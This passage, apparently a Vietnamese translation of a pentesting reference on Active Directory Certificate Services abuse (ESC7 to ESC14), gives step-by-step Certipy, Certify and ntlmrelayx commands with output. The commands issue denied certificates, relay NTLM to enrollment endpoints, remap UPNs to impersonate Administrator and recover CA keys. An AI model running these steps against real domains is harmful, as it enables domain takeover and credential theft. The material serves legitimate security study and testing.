certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Nếu đã đáp ứng các điều kiện tiên quyết cho cuộc tấn công này, chúng ta có thể bắt đầu bằng cách **yêu cầu cấp chứng chỉ dựa trên mẫu `SubCA`**.

**Yêu cầu này sẽ bị từ chối** đấy, nhưng chúng ta sẽ lưu khóa riêng và ghi lại ID yêu cầu.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Với **`Manage CA` và `Manage Certificates`**, sau đó chúng ta có thể **cấp chứng chỉ cho yêu cầu đã thất bại** bằng lệnh `ca` và tham số `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Và cuối cùng, chúng ta có thể **lấy chứng chỉ đã được cấp** bằng lệnh `req` và tham số `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Tấn công 3 – Lạm dụng quyền quản lý chứng chỉ để sửa đổi extension (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Giải thích

Ngoài các cách lạm dụng ESC7 truyền thống (bật thuộc tính EDITF hoặc phê duyệt các yêu cầu đang chờ xử lý), **Certify 2.0** đã công bố một cách khai thác hoàn toàn mới chỉ yêu cầu vai trò *Manage Certificates* (còn gọi là **Certificate Manager / Officer**) trên Enterprise CA.<sup>[[3]](#references)</sup>

Phương thức RPC `ICertAdmin::SetExtension` có thể được thực thi bởi bất kỳ principal nào có quyền *Manage Certificates*. Trước đây, phương thức này được các CA hợp pháp sử dụng để cập nhật extension trên các yêu cầu **đang chờ xử lý**; tuy nhiên, kẻ tấn công có thể lạm dụng nó để **thêm một extension chứng chỉ *không có giá trị mặc định*** (ví dụ: một OID *Certificate Issuance Policy* tùy chỉnh như `1.1.1.1`) vào yêu cầu đang chờ phê duyệt.

Vì template được nhắm đến **không xác định giá trị mặc định cho extension đó**, CA sẽ KHÔNG ghi đè giá trị do kẻ tấn công kiểm soát khi yêu cầu cuối cùng được cấp. Do đó, chứng chỉ thu được chứa một extension do kẻ tấn công lựa chọn, có thể:

* Đáp ứng các yêu cầu về Application / Issuance Policy của những template dễ bị tấn công khác (dẫn đến leo thang đặc quyền).
* Chèn thêm các EKU hoặc policy khiến chứng chỉ được các hệ thống bên thứ ba tin cậy ngoài dự kiến.

Tóm lại, *Manage Certificates* – trước đây được coi là nửa “ít quyền lực hơn” của ESC7 – giờ đây có thể được tận dụng để leo thang đặc quyền toàn diện hoặc duy trì quyền truy cập lâu dài, mà không cần thay đổi cấu hình CA hay có quyền *Manage CA* vốn bị hạn chế chặt chẽ hơn.

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Lạm dụng cách khai thác này bằng Certify 2.0

1. **Gửi một yêu cầu cấp chứng chỉ sẽ tiếp tục ở trạng thái *đang chờ xử lý*.** Có thể buộc yêu cầu ở trạng thái này bằng một template yêu cầu người quản lý phê duyệt:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Thêm một phần mở rộng tùy chỉnh vào yêu cầu đang chờ xử lý** bằng lệnh mới `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *Nếu mẫu chưa định nghĩa tiện ích mở rộng *Certificate Issuance Policies*, giá trị ở trên sẽ được giữ nguyên sau khi cấp.*

3. **Cấp chứng chỉ theo yêu cầu** (nếu vai trò của bạn cũng có quyền phê duyệt *Manage Certificates*) hoặc chờ người vận hành phê duyệt. Sau khi chứng chỉ được cấp, hãy tải xuống:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Chứng chỉ thu được giờ đây chứa OID của chính sách cấp phát độc hại và có thể được sử dụng trong các cuộc tấn công tiếp theo (ví dụ: ESC13, leo thang đặc quyền trong domain, v.v.).

> LƯU Ý: Có thể thực hiện cuộc tấn công tương tự bằng Certipy ≥ 4.7 thông qua lệnh `ca` và tham số `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>NTLM Relay tới các endpoint HTTP của AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Giải thích

> [!TIP]
> Trong các môi trường đã **cài đặt AD CS**, nếu tồn tại một **endpoint web enrollment dễ bị tấn công** và có ít nhất một **mẫu chứng chỉ được công bố** cho phép **máy tính trong domain đăng ký chứng chỉ và xác thực client** (chẳng hạn như mẫu mặc định **`Machine`**), thì **kẻ tấn công có thể xâm nhập bất kỳ máy tính nào đang chạy dịch vụ spooler**!

AD CS hỗ trợ một số **phương thức đăng ký chứng chỉ dựa trên HTTP**, được cung cấp thông qua các vai trò máy chủ bổ sung mà quản trị viên có thể cài đặt. Các giao diện đăng ký chứng chỉ dựa trên HTTP này dễ bị **tấn công NTLM relay**. Từ một **máy đã bị xâm nhập, kẻ tấn công có thể mạo danh bất kỳ tài khoản AD nào xác thực qua NTLM gửi đến**. Khi mạo danh tài khoản nạn nhân, kẻ tấn công có thể truy cập các giao diện web này để **yêu cầu chứng chỉ xác thực client bằng mẫu chứng chỉ `User` hoặc `Machine`**.

- **Giao diện web enrollment** (một ứng dụng ASP cũ có tại `http://<caserver>/certsrv/`) mặc định chỉ dùng HTTP, nên không bảo vệ khỏi các cuộc tấn công NTLM relay. Ngoài ra, giao diện này chỉ cho phép xác thực NTLM qua header HTTP Authorization, khiến các phương thức xác thực an toàn hơn như Kerberos không thể áp dụng.
- **Certificate Enrollment Service** (CES), dịch vụ web **Certificate Enrollment Policy** (CEP) và **Network Device Enrollment Service** (NDES) mặc định hỗ trợ xác thực negotiate qua header HTTP Authorization. Xác thực negotiate **hỗ trợ cả** Kerberos và **NTLM**, cho phép kẻ tấn công **hạ cấp xuống NTLM** trong các cuộc tấn công relay. Mặc dù các dịch vụ web này bật HTTPS theo mặc định, chỉ riêng HTTPS **không bảo vệ khỏi các cuộc tấn công NTLM relay**. Chỉ có thể bảo vệ các dịch vụ HTTPS khỏi tấn công NTLM relay khi kết hợp HTTPS với channel binding. Đáng tiếc là AD CS không bật Extended Protection for Authentication trên IIS, trong khi đây là tính năng cần thiết cho channel binding.<sup>[[6]](#references)</sup>

Một **vấn đề** thường gặp với các cuộc tấn công NTLM relay là **thời lượng ngắn của các phiên NTLM** và việc kẻ tấn công không thể tương tác với các dịch vụ **yêu cầu ký NTLM**.

Tuy nhiên, có thể khắc phục hạn chế này bằng cách khai thác một cuộc tấn công NTLM relay để lấy chứng chỉ cho người dùng: thời hạn hiệu lực của chứng chỉ quyết định thời lượng phiên, và chứng chỉ có thể được sử dụng với các dịch vụ **bắt buộc ký NTLM**. Để biết hướng dẫn sử dụng chứng chỉ bị đánh cắp, hãy tham khảo:


{{#ref}}
account-persistence.md
{{#endref}}

Một hạn chế khác của các cuộc tấn công NTLM relay là **tài khoản nạn nhân phải xác thực tới một máy do kẻ tấn công kiểm soát**. Kẻ tấn công có thể chờ hoặc cố gắng **buộc** quá trình xác thực này diễn ra:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Khai thác**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` liệt kê **các endpoint HTTP AD CS đang được bật**:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Thuộc tính `msPKI-Enrollment-Servers` được các Tổ chức phát hành chứng chỉ (CA) doanh nghiệp sử dụng để lưu trữ các điểm cuối của Dịch vụ đăng ký chứng chỉ (CES). Có thể phân tích và liệt kê các điểm cuối này bằng công cụ **Certutil.exe**:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Lạm dụng bằng Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Lạm dụng bằng [Certipy](https://github.com/ly4k/Certipy)

Theo mặc định, Certipy yêu cầu chứng chỉ dựa trên mẫu `Machine` hoặc `User`, tùy vào việc tên tài khoản có xác thực được chuyển tiếp có kết thúc bằng `$` hay không. Có thể chỉ định một mẫu khác bằng tham số `-template`.

Sau đó, có thể sử dụng một kỹ thuật như [PetitPotam](https://github.com/ly4k/PetitPotam) để buộc hệ thống thực hiện xác thực. Khi xử lý domain controller, cần chỉ định `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Không có phần mở rộng bảo mật - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Giải thích

Phần **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) giá trị cho **`msPKI-Enrollment-Flag`**, được gọi là ESC9, bỏ qua phần `szOID_NTDS_CA_SECURITY_EXT` Phần mở rộng SID từ một chứng chỉ. Các ví dụ ESC9 cũ hơn phụ thuộc vào hành vi tương thích của KDC (`StrongCertificateBindingEnforcement=1`) hoặc một đường ánh xạ Schannel yếu riêng biệt. Giá trị `1` là một **thiết lập tương thích mang tính lịch sử**, không phải thiết lập mặc định hiện nay: Microsoft cho biết KDC override không còn được hỗ trợ kể từ bản cập nhật bảo mật Windows ngày 9 tháng 9 năm 2025. Hãy kiểm tra bản cập nhật thực tế và điểm cuối xác thực của mục tiêu trước khi áp dụng một quy trình cũ.<sup>[[7]](#references)</sup> Xem [hướng dẫn triển khai của Microsoft](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Các điều kiện mà việc thiết lập cờ này trở nên quan trọng bao gồm:

- Trên một KDC cũ hơn và tương thích, chính sách liên kết chứng chỉ có hiệu lực cho phép ánh xạ; hoặc endpoint Schannel bật riêng ánh xạ UPN thông qua `CertificateMappingMethods` bit `0x4`.
- Chứng chỉ được đánh dấu bằng `CT_FLAG_NO_SECURITY_EXTENSION` cờ bên trong `msPKI-Enrollment-Flag` cài đặt.
- Mọi EKU xác thực máy khách đều được chỉ định trong chứng chỉ.
- `GenericWrite` có sẵn quyền đối với bất kỳ tài khoản nào để xâm phạm một tài khoản khác.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Kịch bản lạm dụng

Giả sử `John@corp.local` nắm giữ `GenericWrite` quyền đối với `Jane@corp.local`, với mục tiêu xâm nhập `Administrator@corp.local`. Cái `ESC9` mẫu chứng chỉ, mà `Jane@corp.local` được phép đăng ký vào, được cấu hình với `CT_FLAG_NO_SECURITY_EXTENSION` cờ trong ... của nó `msPKI-Enrollment-Flag` thiết lập.

Ban đầu, `Jane`Hash của nó được lấy bằng Shadow Credentials, nhờ vào `John`của `GenericWrite`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Sau đó, đối với `Jane`, `userPrincipalName` của nó được sửa thành `Administrator`, cố ý bỏ phần tên miền `@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Việc sửa đổi này không vi phạm các ràng buộc, vì `Administrator@corp.local` vẫn tách biệt; đối với `Administrator`, đó là một `userPrincipalName` riêng biệt.

Sau đó, mẫu chứng chỉ `ESC9`, được đánh dấu là có lỗ hổng, được yêu cầu cấp dưới dạng `Jane`:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Lưu ý rằng `userPrincipalName` của chứng chỉ phản ánh `Administrator`, không chứa bất kỳ “object SID” nào.

Đối với `Jane`, `userPrincipalName` sau đó được khôi phục về giá trị ban đầu của cô ấy, `Jane@corp.local`:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Thử xác thực bằng chứng chỉ đã được cấp giờ đây sẽ thu được hàm băm NT của `Administrator@corp.local`. Lệnh phải bao gồm `-domain <domain>` vì chứng chỉ không chỉ định miền:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Ánh xạ chứng chỉ yếu - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Giải thích

Hai chính sách ánh xạ chứng chỉ riêng biệt thường được thảo luận trong ESC10. Hãy kiểm tra thiết lập trên endpoint thực sự xử lý quá trình xác thực liên quan:

- Schannel `CertificateMappingMethods` dưới `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` kiểm soát việc ánh xạ chứng chỉ máy khách TLS trên máy chủ ứng dụng. Bit UPN là `0x4`; mặc định là `0x18` (`0x8 | 0x10`) trên các hệ thống đã cập nhật.
- KDC `StrongCertificateBindingEnforcement` dưới `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` trước đây kiểm soát khả năng tương thích của việc liên kết chứng chỉ Kerberos. Giá trị `1` không còn là giá trị mặc định đáng tin cậy ở thời điểm hiện tại, và Microsoft đã ngừng hỗ trợ cơ chế ghi đè này kể từ bản cập nhật bảo mật Windows ngày 9 tháng 9 năm 2025. Chỉ riêng trạng thái của cơ chế này không cho biết cách Schannel ánh xạ UPN.<sup>[[7]](#references)</sup>

**Trường hợp 1**

Trước đây, khi một KDC phiên bản cũ chấp nhận `StrongCertificateBindingEnforcement=0`; kiểm tra mức cập nhật vì cơ chế ghi đè này không còn được hỗ trợ trên các hệ thống hiện tại đã được vá.

**Trường hợp 2**

Khi endpoint chứng chỉ máy khách Schannel có `CertificateMappingMethods` bit UPN (`0x4`) được bật. Đây là một thiết lập riêng biệt với việc thực thi liên kết mạnh của KDC và vẫn yêu cầu một chứng chỉ xác thực máy khách có thể đăng ký, cùng với quyền kiểm soát thực tế đối với thuộc tính của tài khoản được ánh xạ.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Trường hợp lạm dụng 1

Trong một môi trường triển khai cũ hơn, nơi KDC vẫn chấp nhận `StrongCertificateBindingEnforcement=0`, quyền kiểm soát một tài khoản `userPrincipalName` có thể là một phần của con đường ánh xạ yếu đến một tài khoản khác. Việc đăng ký chứng chỉ, ánh xạ, danh tính mục tiêu và xác thực thành công theo yêu cầu phải được kiểm tra riêng biệt; một `GenericWrite` Chỉ riêng ACE hoặc giá trị registry không đủ để xác định rằng có thể chiếm quyền kiểm soát.

Ví dụ, việc có `GenericWrite` quyền đối với `Jane@corp.local`, kẻ tấn công nhằm xâm nhập trái phép `Administrator@corp.local`. Quy trình này tương tự ESC9, cho phép sử dụng bất kỳ mẫu chứng chỉ nào.

Ban đầu, `Jane`Hash của đối tượng được lấy bằng Shadow Credentials, khai thác việc `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Sau đó, đối với `Jane`, `userPrincipalName` được thay đổi thành `Administrator`, cố ý bỏ qua phần `@corp.local` để tránh vi phạm một ràng buộc.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Sau đó, một chứng chỉ cho phép xác thực máy khách được yêu cầu dưới dạng `Jane`, sử dụng mẫu `User` mặc định.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Đối với `Jane`, `userPrincipalName` của nó sau đó được khôi phục về giá trị ban đầu, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Xác thực bằng chứng chỉ đã lấy được sẽ cho ra hàm băm NT của `Administrator@corp.local`, nên cần chỉ định domain trong lệnh vì chứng chỉ không chứa thông tin về domain.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Trường hợp lạm dụng 2

Khi `CertificateMappingMethods` chứa cờ bit `UPN` (`0x4`), tài khoản A có quyền `GenericWrite` có thể chiếm quyền kiểm soát bất kỳ tài khoản B nào không có thuộc tính `userPrincipalName`, bao gồm cả tài khoản máy và tài khoản quản trị viên miền tích hợp sẵn `Administrator`.

Ở đây, mục tiêu là chiếm quyền kiểm soát `DC$@corp.local`, bắt đầu bằng việc lấy hash của `Jane` thông qua Shadow Credentials, tận dụng `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Đối với `Jane`, `userPrincipalName` sau đó được đặt thành `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Một chứng chỉ dùng để xác thực máy khách được yêu cầu dưới dạng `Jane` bằng cách sử dụng mẫu `User` mặc định.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Sau quá trình này, `Jane` có `userPrincipalName` được khôi phục về trạng thái ban đầu.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Để xác thực qua Schannel, sử dụng tùy chọn `-ldap-shell` của Certipy; việc xác thực thành công được biểu thị bằng `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Thông qua LDAP shell, các lệnh như `set_rbcd` cho phép thực hiện các cuộc tấn công Resource-Based Constrained Delegation (RBCD), có thể khiến bộ điều khiển miền bị xâm phạm.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Lỗ hổng này cũng ảnh hưởng đến mọi tài khoản người dùng không có `userPrincipalName` hoặc có giá trị này không khớp với `sAMAccountName`. `Administrator@corp.local` mặc định là mục tiêu đáng chú ý do có đặc quyền LDAP nâng cao và mặc định không có `userPrincipalName`.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Chuyển tiếp NTLM đến ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Giải thích

Nếu máy chủ CA không được cấu hình với `IF_ENFORCEENCRYPTICERTREQUEST`, có thể thực hiện các cuộc tấn công chuyển tiếp NTLM qua dịch vụ RPC mà không cần ký. [Tham khảo tại đây](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Bạn có thể dùng `certipy` để kiểm tra xem `Enforce Encryption for Requests` có bị vô hiệu hóa hay không; certipy sẽ hiển thị các lỗ hổng `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Kịch bản khai thác

Cần thiết lập một máy chủ relay:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Lưu ý: Đối với bộ điều khiển miền, chúng ta phải chỉ định `-template` trong DomainController.

Hoặc sử dụng [bản fork impacket của sploutchy](https://github.com/sploutchy/impacket) :

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Truy cập shell vào CA của ADCS sử dụng YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Giải thích

Quản trị viên có thể cấu hình Certificate Authority để lưu khóa trên một thiết bị bên ngoài như "Yubico YubiHSM2".

Nếu thiết bị USB được kết nối với máy chủ CA qua cổng USB, hoặc qua máy chủ thiết bị USB trong trường hợp máy chủ CA là máy ảo, Key Storage Provider cần có khóa xác thực (đôi khi được gọi là "mật khẩu") để tạo và sử dụng các khóa trong YubiHSM.

Khóa/mật khẩu này được lưu dưới dạng văn bản thuần trong registry tại `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Tham khảo tại [đây](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Kịch bản khai thác

Nếu khóa riêng của CA được lưu trên một thiết bị USB vật lý khi bạn có quyền truy cập shell, bạn có thể khôi phục khóa đó.

Trước tiên, bạn cần lấy chứng chỉ CA (chứng chỉ này được công khai), sau đó:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Cuối cùng, sử dụng lệnh certutil `-sign` để tạo một chứng chỉ tùy ý mới bằng chứng chỉ CA và khóa riêng của nó.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Lạm dụng liên kết nhóm OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Giải thích

Thuộc tính `msPKI-Certificate-Policy` cho phép thêm chính sách cấp phát vào mẫu chứng chỉ. Có thể tìm thấy các đối tượng `msPKI-Enterprise-Oid` chịu trách nhiệm về chính sách cấp phát trong Configuration Naming Context (CN=OID,CN=Public Key Services,CN=Services) của vùng chứa PKI OID. Một chính sách có thể được liên kết với một nhóm AD thông qua thuộc tính `msDS-OIDToGroupLink` của đối tượng này, cho phép hệ thống cấp quyền cho người dùng xuất trình chứng chỉ như thể người đó là thành viên của nhóm. [Tài liệu tham khảo tại đây](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Nói cách khác, khi người dùng có quyền đăng ký cấp chứng chỉ và chứng chỉ được liên kết với một nhóm OID, người dùng có thể thừa hưởng các đặc quyền của nhóm đó.

Sử dụng [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) để tìm OIDToGroupLink:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Kịch bản lạm dụng

Tìm một quyền của người dùng có thể sử dụng `certipy find` hoặc `Certify.exe find /showAllPermissions`.

Nếu `John` có quyền đăng ký `VulnerableTemplate`, người dùng đó có thể kế thừa các đặc quyền của nhóm `VulnerableGroup`.

Người dùng chỉ cần chỉ định template là sẽ nhận được một chứng chỉ có quyền OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Lạm dụng ánh xạ chứng chỉ tường minh — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Giải thích

Phần mô tả tại https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping rất chi tiết. Dưới đây là trích dẫn từ văn bản gốc.<sup>[[14]](#references)</sup>

ESC14 đề cập đến các lỗ hổng phát sinh từ “ánh xạ chứng chỉ tường minh yếu”, chủ yếu do việc sử dụng sai hoặc cấu hình không an toàn thuộc tính `altSecurityIdentities` trên tài khoản người dùng hoặc máy tính trong Active Directory. Thuộc tính đa giá trị này cho phép quản trị viên liên kết thủ công các chứng chỉ X.509 với một tài khoản AD để xác thực. Khi được điền giá trị, các ánh xạ tường minh này có thể ghi đè logic ánh xạ chứng chỉ mặc định, vốn thường dựa vào UPN hoặc tên DNS trong SAN của chứng chỉ, hoặc SID được nhúng trong phần mở rộng bảo mật `szOID_NTDS_CA_SECURITY_EXT`.

Một ánh xạ được coi là “yếu” khi giá trị chuỗi dùng trong thuộc tính `altSecurityIdentities` để nhận diện chứng chỉ quá rộng, dễ đoán, dựa vào các trường chứng chỉ không duy nhất hoặc sử dụng các thành phần chứng chỉ dễ giả mạo. Nếu kẻ tấn công có thể lấy hoặc tạo một chứng chỉ có các thuộc tính khớp với ánh xạ tường minh được định nghĩa yếu như vậy cho một tài khoản đặc quyền, họ có thể dùng chứng chỉ đó để xác thực và mạo danh tài khoản ấy.

Ví dụ về các chuỗi ánh xạ `altSecurityIdentities` có khả năng yếu bao gồm:

- Chỉ ánh xạ theo Common Name (CN) phổ biến trong trường Subject: ví dụ, `X509:<S>CN=SomeUser`. Kẻ tấn công có thể lấy được chứng chỉ mang CN này từ một nguồn kém an toàn hơn.
- Sử dụng Distinguished Name (DN) quá chung chung của Issuer hoặc DN của Subject mà không có thông tin bổ sung để xác định cụ thể, chẳng hạn số sê-ri hoặc mã định danh khóa của Subject: ví dụ, `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Sử dụng các mẫu có thể dự đoán khác hoặc các mã định danh không dựa trên mật mã mà kẻ tấn công có thể đáp ứng trong một chứng chỉ họ lấy được một cách hợp lệ hoặc giả mạo được (nếu họ đã xâm phạm một CA hoặc tìm thấy một template dễ bị tấn công như trong ESC1).

Thuộc tính `altSecurityIdentities` hỗ trợ nhiều định dạng ánh xạ, chẳng hạn:

- `X509:<I>IssuerDN<S>SubjectDN` (ánh xạ theo DN đầy đủ của Issuer và Subject)
- `X509:<SKI>SubjectKeyIdentifier` (ánh xạ theo giá trị phần mở rộng Subject Key Identifier của chứng chỉ)
- `X509:<SR>SerialNumberBackedByIssuerDN` (ánh xạ theo số sê-ri, được xác định ngầm theo DN của Issuer) - đây không phải định dạng tiêu chuẩn; thông thường định dạng là `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (ánh xạ theo tên RFC822, thường là địa chỉ email, lấy từ SAN)
